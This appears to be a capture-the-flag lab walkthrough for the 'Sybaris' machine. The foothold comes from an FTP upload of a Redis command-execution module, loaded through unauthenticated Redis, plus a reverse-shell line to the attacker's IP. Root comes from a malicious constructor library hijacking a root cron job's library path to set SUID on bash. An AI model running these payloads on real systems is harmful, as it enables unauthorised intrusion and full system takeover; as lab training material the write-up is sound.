## Initial Foothold

Port scan `192.168.132.93`
```
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.2
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxrwxrwx    2 0        0               6 Apr 01  2020 pub [NSE: writeable]
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 192.168.45.203
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 1
|      vsFTPd 3.0.2 - secure, fast, stable
|_End of status
22/tcp   open  ssh     OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 21:94:de:d3:69:64:a8:4d:a8:f0:b5:0a:ea:bd:02:ad (RSA)
|   256 67:42:45:19:8b:f5:f9:a5:a4:cf:fb:87:48:a2:66:d0 (ECDSA)
|_  256 f3:e2:29:a3:41:1e:76:1e:b1:b7:46:dc:0b:b9:91:77 (ED25519)
80/tcp   open  http    Apache httpd 2.4.6 ((CentOS) PHP/7.3.22)
|_http-generator: HTMLy v2.7.5
|_http-favicon: Unknown favicon MD5: A4DA8778FE902EB34FD9A5D4C0A832E1
|_http-title: Sybaris - Just another HTMLy blog
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-robots.txt: 11 disallowed entries 
| /config/ /system/ /themes/ /vendor/ /cache/ 
| /changelog.txt /composer.json /composer.lock /composer.phar /search/ 
|_/admin/
|_http-server-header: Apache/2.4.6 (CentOS) PHP/7.3.22
| http-methods: 
|_  Supported Methods: GET POST
6379/tcp open  redis   Redis key-value store 5.0.9
Service Info: OS: Unix
```
Ports
- 21 (ftp) - anonymous login. Nothing in pub directory. 
```
150 Here comes the directory listing.
drwxrwxrwx    2 0        0               6 Apr 01  2020 pub
226 Directory send OK.
ftp> cd pub
ftp> ls -lah
229 Entering Extended Passive Mode (|||10096|).
150 Here comes the directory listing.
drwxrwxrwx    2 0        0               6 Apr 01  2020 .
drwxr-xr-x    3 0        0              17 Sep 04  2020 ..
226 Directory send OK.
```
- 80 (web) - robots.txt. HTMLy website. On exploitdb only XSS which is unlikely
```
# Disallow directories
Disallow: /config/
Disallow: /system/
Disallow: /themes/
Disallow: /vendor/
Disallow: /cache/

# Disallow files
Disallow: /changelog.txt
Disallow: /composer.json
Disallow: /composer.lock
Disallow: /composer.phar

# Disallow paths
Disallow: /search/
Disallow: /admin/

# Allow themes
Allow: /themes/*/css/
Allow: /themes/*/images/
Allow: /themes/*/img/
Allow: /themes/*/js/
Allow: /themes/*/fonts/

# Allow content images
Allow: /content/images/*.jpg
Allow: /content/images/*.png
Allow: /content/images/*.gif
```

Check everything here against exploitdb. Theres nothing.
```
http://192.168.132.93/composer.lock
```

- 6379 (redis). Enumerate redis with below scripts.
```
┌──(kali㉿kali)-[~/offsec/sybaris]
└─$ nmap -p 6379 --script redis-info,redis-brute 192.168.132.93
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 11:56 -0500
Nmap scan report for 192.168.132.93
Host is up (0.026s latency).

PORT     STATE SERVICE
6379/tcp open  redis
| redis-info: 
|   Version: 5.0.9
|   Operating System: Linux 3.10.0-1127.19.1.el7.x86_64 x86_64
|   Architecture: 64 bits
|   Process ID: 902
|   Used CPU (sys): 0.459524
|   Used CPU (user): 0.419862
|   Connected clients: 1
|   Connected slaves: 0
|   Used memory: 562.47K
|   Role: master
|   Bind addresses: 
|     0.0.0.0
|   Client connections: 
|_    192.168.45.203

Nmap done: 1 IP address (1 host up) scanned in 0.94 seconds
```

From hacktricks, it is possible to load modules onto redis-cli. However we need to be able to upload file onto ftp and we will need to have redis-cli without authentication.
```
┌──(kali㉿kali)-[~/offsec/sybaris/RedisModules-ExecuteCommand]
└─$ sudo make                                        
[sudo] password for kali: 
make -C ./src
make[1]: Entering directory '/home/kali/offsec/sybaris/RedisModules-ExecuteCommand/src'
make -C ../rmutil
make[2]: Entering directory '/home/kali/offsec/sybaris/RedisModules-ExecuteCommand/rmutil'
gcc -g -fPIC -O3 -std=gnu99 -Wall -Wno-unused-function -I../   -c -o util.o util.c
gcc -g -fPIC -O3 -std=gnu99 -Wall -Wno-unused-function -I../   -c -o strings.o strings.c
gcc -g -fPIC -O3 -std=gnu99 -Wall -Wno-unused-function -I../   -c -o sds.o sds.c
gcc -g -fPIC -O3 -std=gnu99 -Wall -Wno-unused-function -I../   -c -o vector.o vector.c
gcc -g -fPIC -O3 -std=gnu99 -Wall -Wno-unused-function -I../   -c -o alloc.o alloc.c
gcc -g -fPIC -O3 -std=gnu99 -Wall -Wno-unused-function -I../   -c -o periodic.o periodic.c
ar rcs librmutil.a util.o strings.o sds.o vector.o alloc.o periodic.o
make[2]: Leaving directory '/home/kali/offsec/sybaris/RedisModules-ExecuteCommand/rmutil'
gcc -I../ -Wall -g -fPIC -lc -lm -std=gnu99     -c -o module.o module.c
module.c: In function ‘DoCommand’:
module.c:16:29: warning: initialization discards ‘const’ qualifier from pointer target type [-Wdiscarded-qualifiers]
   16 |                 char *cmd = RedisModule_StringPtrLen(argv[1], &cmd_len);
      |                             ^~~~~~~~~~~~~~~~~~~~~~~~
module.c:23:29: error: implicit declaration of function ‘strlen’ [-Wimplicit-function-declaration]
   23 |                         if (strlen(buf) + strlen(output) >= size) {
      |                             ^~~~~~
module.c:11:1: note: include ‘<string.h>’ or provide a declaration of ‘strlen’
   10 | #include <netinet/in.h>
  +++ |+#include <string.h>
   11 | 
module.c:23:29: warning: incompatible implicit declaration of built-in function ‘strlen’ [-Wbuiltin-declaration-mismatch]
   23 |                         if (strlen(buf) + strlen(output) >= size) {
      |                             ^~~~~~
module.c:23:29: note: include ‘<string.h>’ or provide a declaration of ‘strlen’
module.c:27:25: error: implicit declaration of function ‘strcat’ [-Wimplicit-function-declaration]
   27 |                         strcat(output, buf);
      |                         ^~~~~~
module.c:27:25: note: include ‘<string.h>’ or provide a declaration of ‘strcat’
module.c:27:25: warning: incompatible implicit declaration of built-in function ‘strcat’ [-Wbuiltin-declaration-mismatch]
module.c:27:25: note: include ‘<string.h>’ or provide a declaration of ‘strcat’
module.c:29:80: warning: incompatible implicit declaration of built-in function ‘strlen’ [-Wbuiltin-declaration-mismatch]
   29 |                 RedisModuleString *ret = RedisModule_CreateString(ctx, output, strlen(output));
      |                                                                                ^~~~~~
module.c:29:80: note: include ‘<string.h>’ or provide a declaration of ‘strlen’
module.c: In function ‘RevShellCommand’:
module.c:41:28: warning: initialization discards ‘const’ qualifier from pointer target type [-Wdiscarded-qualifiers]
   41 |                 char *ip = RedisModule_StringPtrLen(argv[1], &cmd_len);
      |                            ^~~~~~~~~~~~~~~~~~~~~~~~
module.c:42:32: warning: initialization discards ‘const’ qualifier from pointer target type [-Wdiscarded-qualifiers]
   42 |                 char *port_s = RedisModule_StringPtrLen(argv[2], &cmd_len);
      |                                ^~~~~~~~~~~~~~~~~~~~~~~~
module.c:48:38: error: implicit declaration of function ‘inet_addr’ [-Wimplicit-function-declaration]
   48 |                 sa.sin_addr.s_addr = inet_addr(ip);
      |                                      ^~~~~~~~~
module.c:57:17: warning: argument 2 null where non-null expected [-Wnonnull]
   57 |                 execve("/bin/sh", 0, 0);
      |                 ^~~~~~
In file included from module.c:4:
/usr/include/unistd.h:572:12: note: in a call to function ‘execve’ declared ‘nonnull’
  572 | extern int execve (const char *__path, char *const __argv[],
      |            ^~~~~~
make[1]: *** [<builtin>: module.o] Error 1
make[1]: Leaving directory '/home/kali/offsec/sybaris/RedisModules-ExecuteCommand/src'
make: *** [Makefile:18: module.so] Error 2
```

The three errors:
- **`strlen`** (line 23) and **`strcat`** (line 27) → need `<string.h>`. GCC even spells this out for you: _"include `<string.h>` or provide a declaration of `strlen`."_
- **`inet_addr`** (line 48) → need `<arpa/inet.h>`.
**Fix:** open `src/module.c` and add to the include block at the top (around line 4–11, where `<netinet/in.h>` already is):

```
#include <string.h>
#include <arpa/inet.h>
```

Transfer in the module through FTP.
```
┌──(kali㉿kali)-[~/offsec/sybaris/RedisModules-ExecuteCommand]
└─$ sudo make          
make -C ./src
make[1]: Entering directory '/home/kali/offsec/sybaris/RedisModules-ExecuteCommand/src'
make -C ../rmutil
make[2]: Entering directory '/home/kali/offsec/sybaris/RedisModules-ExecuteCommand/rmutil'
make[2]: Nothing to be done for 'all'.
make[2]: Leaving directory '/home/kali/offsec/sybaris/RedisModules-ExecuteCommand/rmutil'
...
...
┌──(kali㉿kali)-[~/offsec/sybaris/RedisModules-ExecuteCommand]
└─$ cd src                        

┌──(kali㉿kali)-[~/offsec/sybaris/RedisModules-ExecuteCommand/src]
└─$ ls
Makefile  module.c  module.o  module.so

┌──(kali㉿kali)-[~/offsec/sybaris/RedisModules-ExecuteCommand/src]
└─$ ftp anonymous@192.168.132.93
Connected to 192.168.132.93.
220 (vsFTPd 3.0.2)
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> put module.so
local: module.so remote: module.so
229 Entering Extended Passive Mode (|||10100|).
553 Could not create file.
ftp> ls
229 Entering Extended Passive Mode (|||10095|).
150 Here comes the directory listing.
drwxrwxrwx    2 0        0               6 Apr 01  2020 pub
226 Directory send OK.
ftp> cd pub
250 Directory successfully changed.
ftp> put module.so
local: module.so remote: module.so
229 Entering Extended Passive Mode (|||10094|).
150 Ok to send data.
100% |***************************************************************************************************************| 47992        1.52 MiB/s    00:00 ETA
226 Transfer complete.
47992 bytes sent in 00:00 (675.84 KiB/s)
ftp> exit
221 Goodbye.
```

Activate module and call reverse shell at port 6379 with redis.
```
┌──(kali㉿kali)-[~/offsec/sybaris/RedisModules-ExecuteCommand/src]
└─$ redis-cli -h 192.168.132.93 
192.168.132.93:6379> MODULE LOAD /var/ftp/pub/module.so
OK
192.168.132.93:6379> system.exec "id"
"uid=1000(pablo) gid=1000(pablo) groups=1000(pablo)\n"
192.168.132.93:6379> system.exec "/bin/bash -i >& /dev/tcp/192.168.45.203/6379 0>&1"
```

### Alternative:
We use: [https://github.com/jas502n/Redis-RCE](https://github.com/jas502n/Redis-RCE). **Remote code execution for redis4 and redis5**

After cloning the git repository, we run the exploit and get rev shell.
```
┌──(kali㉿kali)-[~/Desktop/github_repos/Redis-RCE]  
└─$ python3 redis-rce.py -r 192.168.132.93 -p 6379 -L 192.168.45.203 -P 6379 -f exp_lin.so
```
## Privesc
- `sudo -l` - Nothing
- Check SUID - Nothing
- Check capabilities - Nothing

We check cronjobs.
```
[pablo@sybaris ~]$ cat /etc/crontab; ls -la /etc/cron.*
SHELL=/bin/bash
PATH=/sbin:/bin:/usr/sbin:/usr/bin
LD_LIBRARY_PATH=/usr/lib:/usr/lib64:/usr/local/lib/dev:/usr/local/lib/utils
MAILTO=""

# For details see man 4 crontabs

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name  command to be executed
  *  *  *  *  * root       /usr/bin/log-sweeper
-rw-------. 1 root root  0 Aug  8  2019 /etc/cron.deny

/etc/cron.d:
total 16
drwxr-xr-x.  2 root root   21 Sep  4  2020 .
drwxr-xr-x. 81 root root 8192 Sep 24  2020 ..
-rw-r--r--.  1 root root  128 Aug  8  2019 0hourly

/etc/cron.daily:
total 20
drwxr-xr-x.  2 root root   42 Sep  4  2020 .
drwxr-xr-x. 81 root root 8192 Sep 24  2020 ..
-rwx------.  1 root root  219 Mar 31  2020 logrotate
-rwxr-xr-x.  1 root root  618 Oct 30  2018 man-db.cron

/etc/cron.hourly:
total 16
drwxr-xr-x.  2 root root   22 Jun  9  2014 .
drwxr-xr-x. 81 root root 8192 Sep 24  2020 ..
-rwxr-xr-x.  1 root root  392 Aug  8  2019 0anacron

/etc/cron.monthly:
total 12
drwxr-xr-x.  2 root root    6 Jun  9  2014 .
drwxr-xr-x. 81 root root 8192 Sep 24  2020 ..

/etc/cron.weekly:
total 12
drwxr-xr-x.  2 root root    6 Jun  9  2014 .
drwxr-xr-x. 81 root root 8192 Sep 24  2020 ..

```

We can't read the file.
```
pablo@sybaris bin]$ cat log-sweeper 
[pablo@sybaris bin]$ @�88@8@@@l
[pablo@sybaris bin]$           l
[pablo@sybaris bin]$             ``|� ▒▒`▒`�TT@T@DDP�tdD
[pablo@sybaris bin]$ 
[pablo@sybaris bin]$ 
[pablo@sybaris bin]$ s�linux-x86-64.so.2GNU GNU�P|̌V�so*l}��`^Q�
[pablo@sybaris bin]$ 
[pablo@sybaris bin]$ 
[pablo@sybaris bin]$ __ends_withprint_yellowprint_red_initprint_green_finilibc.so.6readdirsprintfperrorclosedirremoveopendir__libc_start_main_edata__bss_start_endGLIBC_2.2.5Ru▒i       ��`▒` `(`0`8`@`H`PX`    ``
[pablo@sybaris bin]$ 
[pablo@sybaris bin]$ 
[pablo@sybaris bin]$ �{H���5"    �%$     @�%"    h������%▒       h������%        h������%
[pablo@sybaris bin]$     h������% h������% h������% h�p����% �`����% h  �P����% h
[pablo@sybaris bin]$ 
[pablo@sybaris bin]$ ��H���PTI��
[pablo@sybaris bin]$ �`UH-�`H��H��w]øH��t�]��`�����`UH-�`H��H��H��H��?H�H��u]úH��t�]H�ƿ�`����= uUH���~���] ��@H�=� t�H��tU�`H����]�{����s���UH��H��� 
[pablo@sybaris bin]$ 
[pablo@sybaris bin]$ PH�������1
[pablo@sybaris bin]$ ����H��������GH�������=
[pablo@sybaris bin]$ ���E���H������H��������H������H�������H�E�H�������H�E�H�}��`���H�E�H�����������AWA��AVI��AUI��ATL�%X UH�-X SL)�1�H��H������H��t�L��L��D��A��H��H9�u�H�[]A\A]A^A_Ðf.���H�H��/var/logopendir/var/log/%s.gz0����|l���LY����L��������
[pablo@sybaris bin]$                                                               
```

Strings it.
```
[pablo@sybaris bin]$ strings log-sweeper 
/lib64/ld-linux-x86-64.so.2
so*l
utils.so
__gmon_start__
ends_with
print_yellow
print_red
_init
print_green
_fini
libc.so.6
readdir
sprintf
perror
closedir
remove
opendir
__libc_start_main
_edata
__bss_start
_end
GLIBC_2.2.5
5"       
%$       
%"       
[]A\A]A^A_
/var/log
opendir
/var/log/%s
;*3$"
GCC: (GNU) 4.8.5 20150623 (Red Hat 4.8.5-39)
crtstuff.c
__JCR_LIST__
deregister_tm_clones
__do_global_dtors_aux
completed.6355
__do_global_dtors_aux_fini_array_entry
frame_dummy
__frame_dummy_init_array_entry
sweeper.c
__FRAME_END__
__JCR_END__
__init_array_end
_DYNAMIC
__init_array_start
__GNU_EH_FRAME_HDR
_GLOBAL_OFFSET_TABLE_
__libc_csu_fini
remove@@GLIBC_2.2.5
print_green
print_yellow
_edata
opendir@@GLIBC_2.2.5
closedir@@GLIBC_2.2.5
__libc_start_main@@GLIBC_2.2.5
__data_start
__gmon_start__
__dso_handle
_IO_stdin_used
readdir@@GLIBC_2.2.5
__libc_csu_init
__bss_start
main
ends_with
print_red
perror@@GLIBC_2.2.5
sprintf@@GLIBC_2.2.5
__TMC_END__
.symtab
.strtab
.shstrtab
.interp
.note.ABI-tag
.note.gnu.build-id
.gnu.hash
.dynsym
.dynstr
.gnu.version
.gnu.version_r
.rela.dyn
.rela.plt
.init
.text
.fini
.rodata
.eh_frame_hdr
.eh_frame
.init_array
.fini_array
.jcr
.dynamic
.got
.got.plt
.data
.bss
.comment

```

We realised the binary uses a utils.so file. 
```
[pablo@sybaris bin]$  find / -name utils.so 2>/dev/null
/usr/local/lib/utils/utils.so
```

This file exists in /usr/local/lib/utils/utils.so. According to /etc/crontab, the /usr/local/lib/utils/ folder is the last folder that it searches for .so files in the hierarchy. 
```
LD_LIBRARY_PATH=/usr/lib:/usr/lib64:/usr/local/lib/dev:/usr/local/lib/utils
```
If we are allowed to write to any of the directories that come before it, we might be able to use this to escalate privileges.

We are allowed to write into /usr/local/lib/dev/. Since crontab will search this directory before /usr/local/lib/utils/, we can write a malicious utils.so file to /usr/local/lib/dev/, and the cronjob will use that instead.
```
[pablo@sybaris bin]$ cd /usr/local
[pablo@sybaris local]$ cd lib
[pablo@sybaris lib]$ ls -lah
total 0
drwxr-xr-x.  4 root root  30 Sep  7  2020 .
drwxr-xr-x. 12 root root 131 Sep  4  2020 ..
drwxrwxrwx   2 root root   6 Sep  7  2020 dev
drwxr-xr-x.  2 root root  22 Sep  4  2020 utils
```

We create a C script that will set the SUID bit of /bin/bash `linux-set-bash-suid.c`.
```
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor)); 

void inject() {
        system("chmod +s /bin/bash");
}
```

Transfer to target machine and compile. Now wait for a few minutes.
```
[pablo@sybaris dev]$ wget http://192.168.45.203/linux-set-bash-suid.c
--2026-12-08 12:50:57--  http://192.168.45.203/linux-set-bash-suid.c
Connecting to 192.168.45.203:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 149 [text/x-csrc]
Saving to: ‘linux-set-bash-suid.c’

100%[==================================================================================================================>] 149         --.-K/s   in 0.001s  

2026-12-08 12:50:57 (158 KB/s) - ‘linux-set-bash-suid.c’ saved [149/149]

[pablo@sybaris dev]$ gcc -fPIC -shared linux-set-bash-suid.c -o utils.so
[pablo@sybaris dev]$ ls
linux-set-bash-suid.c  utils.so
```

Wait 1 minute.
```
[pablo@sybaris dev]$ ls -lah /bin/bash
-rwsr-sr-x. 1 root root 942K Mar 31  2020 /bin/bash
[pablo@sybaris dev]$ bash -p
bash-4.2# whoami
root
```